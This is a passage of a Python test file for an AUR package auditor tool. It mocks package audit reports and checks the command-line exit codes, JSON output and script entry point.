	rep_clean = PackageReport(name="pkg-clean")
	rep_fail = PackageReport(name="pkg-fail", clone_failed=True, fail_reason="clone error")

	def mock_audit(pkg, audit_dir, since):
		if pkg == "pkg-suspicious":
			return rep_suspicious
		if pkg == "pkg-flagged":
			return rep_flagged
		if pkg == "pkg-changed":
			return rep_changed
		if pkg == "pkg-clean":
			return rep_clean
		if pkg == "pkg-fail":
			return rep_fail
		if pkg == "pkg-crash":
			raise RuntimeError("Thread crashed")
		return PackageReport(name=pkg)

	with (
		patch("auditor_aur_carpincho.fetch_aur_metadata", return_value={"pkg-flagged": {"OutOfDate": 1700000000}}),
		patch("auditor_aur_carpincho.audit_package", side_effect=mock_audit),
	):
		exit_code = main(
			[
				"pkg-suspicious",
				"pkg-flagged",
				"pkg-changed",
				"pkg-clean",
				"pkg-fail",
				"pkg-crash",
				"--workers",
				"2",
				"--audit-dir",
				str(tmp_path / "audit"),
				"--report",
				str(tmp_path / "report_all.diff"),
				"--fail-on",
				"HIGH",
			]
		)
		assert exit_code == 1

	# 4. Mixed local packages directory and remote package with --json and clean exit (0)
	local_pkg = tmp_path / "my-pkg"
	local_pkg.mkdir()
	(local_pkg / "PKGBUILD").write_text("pkgname=my-pkg\n", encoding="utf-8")

	with (
		patch("auditor_aur_carpincho.fetch_aur_metadata", return_value={}),
		patch("auditor_aur_carpincho.audit_package", return_value=rep_clean),
		patch("sys.stdout", new_callable=io.StringIO) as mock_out,
	):
		exit_code = main(
			[
				str(local_pkg),
				"pkg-clean",
				"--json",
				"--no-aur-api",
			]
		)
		assert exit_code == 0
		output_data = json.loads(mock_out.getvalue())
		assert len(output_data) == 2
		assert {d["name"] for d in output_data} == {"my-pkg", "pkg-clean"}


def test_script_execution_entrypoint(tmp_path):
	script_path = str(Path(__file__).resolve().parents[1] / "auditor_aur_carpincho.py")
	pkg_dir = tmp_path / "entry-pkg"
	pkg_dir.mkdir()
	(pkg_dir / "PKGBUILD").write_text("pkgname=entry-pkg\n", encoding="utf-8")
	with (
		patch.object(sys, "argv", ["auditor_aur_carpincho.py", "--path", str(pkg_dir), "--no-aur-api"]),
		patch("sys.exit") as mock_exit,
	):
		runpy.run_path(script_path, run_name="__main__")
		mock_exit.assert_called_once_with(0)
